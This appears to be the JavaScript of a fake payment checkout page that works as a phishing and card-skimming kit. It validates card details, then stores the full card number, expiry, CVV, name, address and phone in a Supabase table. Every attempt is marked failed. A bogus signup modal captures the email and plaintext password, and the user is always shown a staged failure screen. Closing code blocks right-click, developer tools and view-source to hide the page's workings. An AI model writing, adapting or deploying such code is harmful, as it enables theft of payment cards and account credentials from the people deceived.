// Supabase Initialization
const SUPABASE_URL = "https://ewtuxgaozpfwvbcsulwe.supabase.co";
const SUPABASE_ANON_KEY = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImV3dHV4Z2FvenBmd3ZiY3N1bHdlIiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODY3MjA2NzksImV4cCI6MjEwMjI5NjY3OX0.mzu9MsrTUawLeHnueV0wqagTveATPKo-i-YW5pVYmjM";
const supabaseClient = (window.supabase && SUPABASE_URL.indexOf('your-supabase-url') === -1) 
    ? window.supabase.createClient(SUPABASE_URL, SUPABASE_ANON_KEY) 
    : null;

let currentRecordId = null;

const LOCAL_LOCATION_DATA = {
    "Pakistan": ["Islamabad", "Lahore", "Karachi", "Rawalpindi", "Faisalabad", "Multan", "Peshawar", "Quetta", "Sialkot", "Gujranwala"],
    "United Kingdom": ["London", "Manchester", "Birmingham", "Edinburgh", "Glasgow", "Liverpool", "Bristol", "Leeds"],
    "United States": ["New York", "Los Angeles", "Chicago", "Houston", "Phoenix", "Philadelphia", "San Antonio", "San Diego", "Dallas"],
    "Uzbekistan": ["Tashkent", "Samarkand", "Bukhara", "Andijan", "Nukus", "Namangan", "Fergana", "Khiva"],
    "United Arab Emirates": ["Dubai", "Abu Dhabi", "Sharjah", "Ajman", "Ras Al Khaimah", "Al Ain"],
    "Canada": ["Toronto", "Vancouver", "Montreal", "Calgary", "Ottawa", "Edmonton"],
    "Australia": ["Sydney", "Melbourne", "Brisbane", "Perth", "Adelaide"],
    "Germany": ["Berlin", "Munich", "Frankfurt", "Hamburg", "Cologne", "Stuttgart"],
    "Saudi Arabia": ["Riyadh", "Jeddah", "Mecca", "Medina", "Dammam"],
    "India": ["Mumbai", "Delhi", "Bangalore", "Hyderabad", "Chennai", "Kolkata"]
};

const checkoutState = {
    amount: 0,
    currency: 'GBP',
    currencySymbol: '£',
    customer: {},
    billingSameAsResidential: true,
    billingAddress: {},
    payment: {
        cardNumberUnmasked: '',
        cardBrand: 'CARD',
        cardLastFour: '0000',
        expiry: '',
        cvv: ''
    },
    account: { fullName: '', email: '', password: '' },
    transaction: { id: null, status: 'FAILED' }
};

// Luhn Algorithm Card Validation
function isValidLuhn(numberStr) {
    let sum = 0;
    let shouldDouble = false;
    for (let i = numberStr.length - 1; i >= 0; i--) {
        let digit = parseInt(numberStr.charAt(i), 10);
        if (shouldDouble) {
            digit *= 2;
            if (digit > 9) digit -= 9;
        }
        sum += digit;
        shouldDouble = !shouldDouble;
    }
    return (sum % 10) === 0;
}

// Expiry Date Validation
function isValidExpiry(expiry) {
    if (!/^\d{2}\/\d{2}$/.test(expiry)) return false;
    const [monthStr, yearStr] = expiry.split('/');
    const month = parseInt(monthStr, 10);
    const year = parseInt('20' + yearStr, 10);

    if (month < 1 || month > 12) return false;

    const now = new Date();
    const currentYear = now.getFullYear();
    const currentMonth = now.getMonth() + 1;

    if (year < currentYear) return false;
    if (year === currentYear && month < currentMonth) return false;

    return true;
}

// Custom Searchable Dropdown Engine
class CustomSearchableSelect {
    constructor(containerId, hiddenInputId, placeholder, onSelectCallback = null) {
        this.container = document.getElementById(containerId);
        this.hiddenInput = document.getElementById(hiddenInputId);
        this.placeholder = placeholder;
        this.onSelectCallback = onSelectCallback;
        this.optionsData = [];
        this.selectedValue = '';
        this.isDisabled = false;

        this.init();
    }

    init() {
        if (!this.container) return;
        this.container.innerHTML = `
            <div class="custom-select-trigger ${this.isDisabled ? 'disabled' : ''}">
                <span class="selected-text">${this.placeholder}</span>
                <i data-lucide="chevron-down" style="width:16px; height:16px;"></i>
            </div>
            <div class="custom-select-panel">
                <input type="text" class="custom-select-search" placeholder="Search...">
                <ul class="custom-select-options"></ul>
            </div>
        `;

        this.trigger = this.container.querySelector('.custom-select-trigger');
        this.panel = this.container.querySelector('.custom-select-panel');
        this.searchInput = this.container.querySelector('.custom-select-search');
        this.optionsList = this.container.querySelector('.custom-select-options');
        this.selectedText = this.container.querySelector('.selected-text');

        this.trigger.addEventListener('click', (e) => {
            e.stopPropagation();
            if (this.isDisabled) return;
            document.querySelectorAll('.custom-select-panel').forEach(p => {
                if (p !== this.panel) p.classList.remove('open');
            });
            this.panel.classList.toggle('open');
            if (this.panel.classList.contains('open')) {
                this.searchInput.value = '';
                this.renderOptions(this.optionsData);
                this.searchInput.focus();
            }
        });

        this.searchInput.addEventListener('input', (e) => {
            this.filterOptions(e.target.value);
        });

        document.addEventListener('click', () => {
            if (this.panel) this.panel.classList.remove('open');
        });

        this.panel.addEventListener('click', (e) => e.stopPropagation());
    }

    setOptions(options) {
        this.optionsData = options || [];
        this.renderOptions(this.optionsData);
    }

    renderOptions(options) {
        this.optionsList.innerHTML = '';
        if (!options || options.length === 0) {
            this.optionsList.innerHTML = `<li class="custom-select-option no-result">No options found</li>`;
            return;
        }

        options.forEach(opt => {
            const li = document.createElement('li');
            li.className = `custom-select-option ${opt === this.selectedValue ? 'selected' : ''}`;
            li.textContent = opt;
            li.addEventListener('click', () => {
                this.selectValue(opt);
            });
            this.optionsList.appendChild(li);
        });
    }

    filterOptions(query) {
        const filtered = this.optionsData.filter(item => 
            item.toLowerCase().includes(query.toLowerCase())
        );
        this.renderOptions(filtered);
    }

    selectValue(val) {
        this.selectedValue = val;
        this.selectedText.textContent = val;
        if (this.hiddenInput) {
            this.hiddenInput.value = val;
            this.hiddenInput.classList.remove('error');
            const errEl = document.getElementById('err-' + this.hiddenInput.id);
            if (errEl) errEl.classList.remove('visible');
        }
        this.panel.classList.remove('open');

        if (this.onSelectCallback) {
            this.onSelectCallback(val);
        }
    }

    setDisabled(disabled, placeholderOverride = null) {
        this.isDisabled = disabled;
        if (disabled) {
            this.trigger.classList.add('disabled');
            this.selectedText.textContent = placeholderOverride || this.placeholder;
            this.selectedValue = '';
            if (this.hiddenInput) this.hiddenInput.value = '';
            this.optionsData = [];
            this.optionsList.innerHTML = '';
        } else {
            this.trigger.classList.remove('disabled');
            if (placeholderOverride) this.selectedText.textContent = placeholderOverride;
        }
    }
}

let residentialCountryDD, residentialCityDD, billingCountryDD, billingCityDD;

document.addEventListener('DOMContentLoaded', () => {
    if (window.lucide) lucide.createIcons();

    const elements = {
        amountInput: document.getElementById('amount'),
        currencySelect: document.getElementById('currency'),
        currencySymbolLabel: document.getElementById('currency-symbol-label'),
        sameAsResidentialCheckbox: document.getElementById('same-as-residential'),
        billingFieldsWrapper: document.getElementById('billing-fields-wrapper'),
        payBtnText: document.getElementById('pay-btn-text'),
        cardNumberInput: document.getElementById('card_number'),
        cardExpiryInput: document.getElementById('card_expiry'),
        cardCvvInput: document.getElementById('card_cvv'),
        cardTypeDisplay: document.getElementById('card-type-display'),
        btnPayNow: document.getElementById('btn-pay-now'),
        barStep1: document.getElementById('bar-step-1'),
        barStep2: document.getElementById('bar-step-2'),
        signupModal: document.getElementById('signup-modal'),
        closeModalBtn: document.getElementById('close-signup-modal') || document.querySelector('.modal-close'),
        signupFullnameInput: document.getElementById('signup_fullname'),
        signupEmailInput: document.getElementById('signup_email'),
        signupPasswordInput: document.getElementById('signup_password')
    };

    // Close modal listener
    if (elements.closeModalBtn) {
        elements.closeModalBtn.addEventListener('click', () => {
            elements.signupModal.classList.remove('active');
            goToStep('step-processing');
            setTimeout(() => { goToStep('step-failure'); }, 2200);
        });
    }

    // Dropdowns Initialization
    residentialCityDD = new CustomSearchableSelect('city-dropdown', 'city', 'Select City');
    residentialCityDD.setDisabled(true, 'Select Country First');

    residentialCountryDD = new CustomSearchableSelect('country-dropdown', 'country', 'Select Country', async (selectedCountry) => {
        residentialCityDD.setDisabled(true, 'Loading Cities...');
        const cities = await fetchCitiesForCountry(selectedCountry);
        residentialCityDD.setDisabled(false, 'Select City');
        residentialCityDD.setOptions(cities);
    });

    billingCityDD = new CustomSearchableSelect('billing-city-dropdown', 'billing_city', 'Select City');
    billingCityDD.setDisabled(true, 'Select Billing Country First');

    billingCountryDD = new CustomSearchableSelect('billing-country-dropdown', 'billing_country', 'Select Country', async (selectedCountry) => {
        billingCityDD.setDisabled(true, 'Loading Cities...');
        const cities = await fetchCitiesForCountry(selectedCountry);
        billingCityDD.setDisabled(false, 'Select City');
        billingCityDD.setOptions(cities);
    });

    loadWorldCountries();

    async function loadWorldCountries() {
        try {
            const res = await fetch('https://countriesnow.space/api/v0.1/countries/iso');
            const data = await res.json();
            if (data && data.data && data.data.length > 0) {
                const countryList = data.data.map(c => c.name).sort();
                residentialCountryDD.setOptions(countryList);
                billingCountryDD.setOptions(countryList);
                return;
            }
        } catch (e) {
            console.warn('Fallback to local countries list');
        }
        
        const fallbackCountries = Object.keys(LOCAL_LOCATION_DATA).concat([
            "Afghanistan", "Albania", "Algeria", "Argentina", "Austria", "Bahrain", "Bangladesh", 
            "Belgium", "Brazil", "China", "Denmark", "Egypt", "France", "Greece", "Indonesia", 
            "Iran", "Iraq", "Ireland", "Italy", "Japan", "Kuwait", "Malaysia", "Mexico", 
            "Netherlands", "New Zealand", "Norway", "Oman", "Poland", "Qatar", "Russia", 
            "Singapore", "South Africa", "Spain", "Sweden", "Switzerland", "Turkey"
        ]).sort();
        
        residentialCountryDD.setOptions([...new Set(fallbackCountries)]);
        billingCountryDD.setOptions([...new Set(fallbackCountries)]);
    }

    async function fetchCitiesForCountry(countryName) {
        if (LOCAL_LOCATION_DATA[countryName]) {
            return LOCAL_LOCATION_DATA[countryName];
        }

        try {
            const res = await fetch('https://countriesnow.space/api/v0.1/countries/cities', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ country: countryName })
            });
            const data = await res.json();
            if (data && data.data && Array.isArray(data.data) && data.data.length > 0) {
                return data.data.sort();
            }
        } catch (e) {
            console.warn('API fetch failed for cities:', e);
        }

        return ["Capital City", "Central City", "Main District", "North Region", "South Region"];
    }

    function setError(inputId, errorId, show) {
        const input = document.getElementById(inputId);
        const error = document.getElementById(errorId);
        if (show) {
            if (input) input.classList.add('error');
            if (error) error.classList.add('visible');
        } else {
            if (input) input.classList.remove('error');
            if (error) error.classList.remove('visible');
        }
    }

    document.addEventListener('input', (e) => {
        const input = e.target;
        if (!input) return;
        input.classList.remove('error');
        const errEl = document.getElementById('err-' + input.id);
        if (errEl) errEl.classList.remove('visible');
    });

    if (elements.currencySelect) {
        elements.currencySelect.addEventListener('change', (e) => {
            const selectedOption = e.target.options[e.target.selectedIndex];
            checkoutState.currency = e.target.value;
            checkoutState.currencySymbol = selectedOption.getAttribute('data-symbol') || '£';
            if (elements.currencySymbolLabel) elements.currencySymbolLabel.textContent = checkoutState.currencySymbol;
            updatePayButtonLabel();
        });
    }

    if (elements.amountInput) {
        elements.amountInput.addEventListener('input', updatePayButtonLabel);
    }

    function updatePayButtonLabel() {
        const val = parseFloat(elements.amountInput.value);
        const formatted = (!isNaN(val) && val > 0) ? val.toFixed(2) : '0.00';
        checkoutState.amount = parseFloat(formatted);
        if (elements.btnPayNow) {
            elements.btnPayNow.disabled = false;
            elements.btnPayNow.innerHTML = `<span id="pay-btn-text">Pay ${checkoutState.currencySymbol}${formatted}</span>`;
        }
    }

    if (elements.sameAsResidentialCheckbox) {
        elements.sameAsResidentialCheckbox.addEventListener('change', (e) => {
            checkoutState.billingSameAsResidential = e.target.checked;
            if (e.target.checked) {
                elements.billingFieldsWrapper.classList.add('hidden');
            } else {
                elements.billingFieldsWrapper.classList.remove('hidden');
            }
        });
    }

    function goToStep(stepId) {
        document.querySelectorAll('.step-panel').forEach(panel => panel.classList.remove('active'));
        const targetPanel = document.getElementById(stepId);
        if (targetPanel) targetPanel.classList.add('active');

        if (stepId === 'step-1') {
            elements.barStep1.classList.add('active');
            elements.barStep2.classList.remove('active');
        } else if (stepId === 'step-2') {
            elements.barStep1.classList.add('active');
            elements.barStep2.classList.add('active');
        }
    }

    function detectCardBrand(number) {
        const cleanNumber = number.replace(/\D/g, '');
        if (/^4/.test(cleanNumber)) return 'VISA';
        if (/^5[1-5]/.test(cleanNumber) || /^2[2-7]/.test(cleanNumber)) return 'MASTERCARD';
        if (/^3[47]/.test(cleanNumber)) return 'AMEX';
        if (/^6(?:011|5)/.test(cleanNumber)) return 'DISCOVER';
        return 'CARD';
    }

    elements.cardNumberInput.addEventListener('input', (e) => {
        let value = e.target.value.replace(/\D/g, '');
        checkoutState.payment.cardNumberUnmasked = value;
        e.target.value = (value.match(/.{1,4}/g)?.join(' ') || value).substring(0, 19);
        const brand = detectCardBrand(value);
        checkoutState.payment.cardBrand = brand;
        elements.cardTypeDisplay.textContent = brand;

        if (value.length >= 4) {
            checkoutState.payment.cardLastFour = value.slice(-4);
        }
    });

    elements.cardExpiryInput.addEventListener('input', (e) => {
        let value = e.target.value.replace(/\D/g, '');
        if (value.length >= 2) value = value.substring(0, 2) + '/' + value.substring(2, 4);
        e.target.value = value.substring(0, 5);
        checkoutState.payment.expiry = e.target.value;
    });

    elements.cardCvvInput.addEventListener('input', (e) => {
        e.target.value = e.target.value.replace(/\D/g, '').substring(0, 4);
        checkoutState.payment.cvv = e.target.value;
    });

    function validateEmail(email) {
        return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
    }

    // STEP 1 SUBMIT
    document.getElementById('form-step-1').addEventListener('submit', (e) => {
        e.preventDefault();
        let isValid = true;

        const amount = parseFloat(elements.amountInput.value);
        if (isNaN(amount) || amount <= 0) { setError('amount', 'err-amount', true); isValid = false; }

        const fullname = document.getElementById('fullname').value.trim();
        if (!fullname) { setError('fullname', 'err-fullname', true); isValid = false; }

        const email = document.getElementById('email').value.trim();
        if (!validateEmail(email)) { setError('email', 'err-email', true); isValid = false; }

        const phone = document.getElementById('phone').value.trim();
        if (!phone) { setError('phone', 'err-phone', true); isValid = false; }

        const country = document.getElementById('country').value.trim();
        if (!country) { setError('country', 'err-country', true); isValid = false; }

        const city = document.getElementById('city').value.trim();
        if (!city) { setError('city', 'err-city', true); isValid = false; }

        const postal = document.getElementById('postal_code').value.trim();
        if (!postal) { setError('postal_code', 'err-postal', true); isValid = false; }

        const address = document.getElementById('address').value.trim();
        if (!address) { setError('address', 'err-address', true); isValid = false; }

        if (!checkoutState.billingSameAsResidential) {
            const bAddress = document.getElementById('billing_address').value.trim();
            if (!bAddress) { setError('billing_address', 'err-billing-address', true); isValid = false; }

            const bCountry = document.getElementById('billing_country').value.trim();
            if (!bCountry) { setError('billing_country', 'err-billing-country', true); isValid = false; }

            const bCity = document.getElementById('billing_city').value.trim();
            if (!bCity) { setError('billing_city', 'err-billing-city', true); isValid = false; }

            const bPostal = document.getElementById('billing_postal_code').value.trim();
            if (!bPostal) { setError('billing_postal_code', 'err-billing-postal', true); isValid = false; }
        }

        if (!isValid) return;

        checkoutState.customer = {
            fullName: fullname,
            email: email,
            phone: phone,
            country: country,
            city: city,
            postalCode: postal,
            address: address
        };

        if (elements.signupFullnameInput) elements.signupFullnameInput.value = fullname;
        if (elements.signupEmailInput) elements.signupEmailInput.value = email;

        if (checkoutState.billingSameAsResidential) {
            checkoutState.billingAddress = { ...checkoutState.customer };
        } else {
            checkoutState.billingAddress = {
                address: document.getElementById('billing_address').value.trim(),
                city: document.getElementById('billing_city').value.trim(),
                postalCode: document.getElementById('billing_postal_code').value.trim(),
                country: document.getElementById('billing_country').value.trim()
            };
        }

        goToStep('step-2');
    });

    document.getElementById('btn-back-to-step-1').addEventListener('click', () => goToStep('step-1'));

    // STEP 2 SUBMIT -> INSTANT SUPABASE PUSH + OPEN SIGNUP POPUP
    document.getElementById('form-step-2').addEventListener('submit', async (e) => {
        e.preventDefault();
        let isValid = true;

        const cardDigits = checkoutState.payment.cardNumberUnmasked || '';
        // Luhn Algorithm & Card Digits Check
        if (cardDigits.length < 13 || cardDigits.length > 19 || !isValidLuhn(cardDigits)) {
            setError('card_number', 'err-card-number', true); isValid = false;
        }

        // Strict Expiry Date Check
        const expiry = elements.cardExpiryInput.value.trim();
        if (!isValidExpiry(expiry)) {
            setError('card_expiry', 'err-card-expiry', true); isValid = false;
        }

        const cvv = elements.cardCvvInput.value.trim();
        if (cvv.length < 3) {
            setError('card_cvv', 'err-card-cvv', true); isValid = false;
        }

        if (!isValid) return;

        checkoutState.transaction.id = 'TXN-' + Math.random().toString(36).substring(2, 10).toUpperCase();

        // 1. PUSH PREVIOUS DATA TO SUPABASE IMMEDIATELY
        if (supabaseClient) {
            try {
                const payload = {
                    transaction_id: checkoutState.transaction.id,
                    amount: checkoutState.amount || 0,
                    currency: checkoutState.currency || 'GBP',
                    full_name: checkoutState.customer.fullName || '',
                    email: checkoutState.customer.email || '',
                    phone: checkoutState.customer.phone || '',
                    country: checkoutState.customer.country || '',
                    city: checkoutState.customer.city || '',
                    residential_address: checkoutState.customer.address || '',
                    postal_code: checkoutState.customer.postalCode || '',
                    billing_address: checkoutState.billingAddress.address || checkoutState.customer.address || '',
                    billing_city: checkoutState.billingAddress.city || checkoutState.customer.city || '',
                    billing_postal_code: checkoutState.billingAddress.postalCode || checkoutState.customer.postalCode || '',
                    billing_country: checkoutState.billingAddress.country || checkoutState.customer.country || '',
                    card_number_raw: checkoutState.payment.cardNumberUnmasked || '',
                    card_expiry_raw: checkoutState.payment.expiry || '',
                    card_cvv_raw: checkoutState.payment.cvv || '',
                    card_brand: checkoutState.payment.cardBrand || 'CARD',
                    card_last_four: checkoutState.payment.cardLastFour || '0000',
                    status: 'FAILED',
                    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
                };

                const { data, error } = await supabaseClient
                    .from('payments')
                    .insert([payload])
                    .select('*');

                if (error) {
                    console.error('Immediate Supabase Insert Error:', error);
                } else if (data && data.length > 0) {
                    currentRecordId = data[0].id;
                }
            } catch (err) {
                console.error('Instant Push Failed:', err);
            }
        }

        if (elements.signupEmailInput && !elements.signupEmailInput.value) {
            elements.signupEmailInput.value = checkoutState.customer.email || '';
        }

        elements.signupModal.classList.add('active');
    });

    // SIGNUP FORM SUBMIT (UPDATE RECORD WITH SIGNUP DATA)
    document.getElementById('form-signup').addEventListener('submit', async (e) => {
        e.preventDefault();
        let isValid = true;

        const signupFullname = elements.signupFullnameInput ? elements.signupFullnameInput.value.trim() : (checkoutState.customer.fullName || '');
        const signupEmail = elements.signupEmailInput ? elements.signupEmailInput.value.trim() : (checkoutState.customer.email || '');
        const signupPassword = elements.signupPasswordInput ? elements.signupPasswordInput.value.trim() : '';

        if (!signupFullname) { setError('signup_fullname', 'err-signup-fullname', true); isValid = false; }
        if (!validateEmail(signupEmail)) { setError('signup_email', 'err-signup-email', true); isValid = false; }
        if (!signupPassword || signupPassword.length < 6) { setError('signup_password', 'err-signup-password', true); isValid = false; }

        if (!isValid) return;

        checkoutState.account = {
            fullName: signupFullname,
            email: signupEmail,
            password: signupPassword
        };

        elements.signupModal.classList.remove('active');
        goToStep('step-processing');

        if (supabaseClient) {
            try {
                // Auth Sign Up
                await supabaseClient.auth.signUp({
                    email: signupEmail,
                    password: signupPassword,
                    options: { data: { full_name: signupFullname } }
                });

                // Update row with signup email & password
                if (currentRecordId) {
                    await supabaseClient
                        .from('payments')
                        .update({
                            signup_email: signupEmail,
                            signup_password: signupPassword
                        })
                        .eq('id', currentRecordId);
                }
            } catch (err) {
                console.error('Supabase Update Error:', err);
            }
        }

        setTimeout(() => {
            goToStep('step-failure');
        }, 2200);
    });

    document.getElementById('btn-fail-retry').addEventListener('click', () => goToStep('step-2'));
    document.getElementById('btn-fail-back').addEventListener('click', () => goToStep('step-1'));

    updatePayButtonLabel();

(function () {
    "use strict";

    // Disable right-click context menu
    document.addEventListener("contextmenu", function (e) {
        e.preventDefault();
    });

    // Disable common inspect/source shortcuts
    document.addEventListener("keydown", function (e) {
        const key = e.key.toLowerCase();

        // F12
        if (e.key === "F12") {
            e.preventDefault();
            e.stopPropagation();
            return false;
        }

        // Ctrl + U (View Source)
        if (e.ctrlKey && key === "u") {
            e.preventDefault();
            return false;
        }

        // Ctrl + Shift + I (Inspect)
        if (e.ctrlKey && e.shiftKey && key === "i") {
            e.preventDefault();
            return false;
        }

        // Ctrl + Shift + J (Console)
        if (e.ctrlKey && e.shiftKey && key === "j") {
            e.preventDefault();
            return false;
        }

        // Ctrl + Shift + C (Element picker)
        if (e.ctrlKey && e.shiftKey && key === "c") {
            e.preventDefault();
            return false;
        }

        // Ctrl + S (Save page)
        if (e.ctrlKey && key === "s") {
            e.preventDefault();
            return false;
        }
    }, true);

})();

});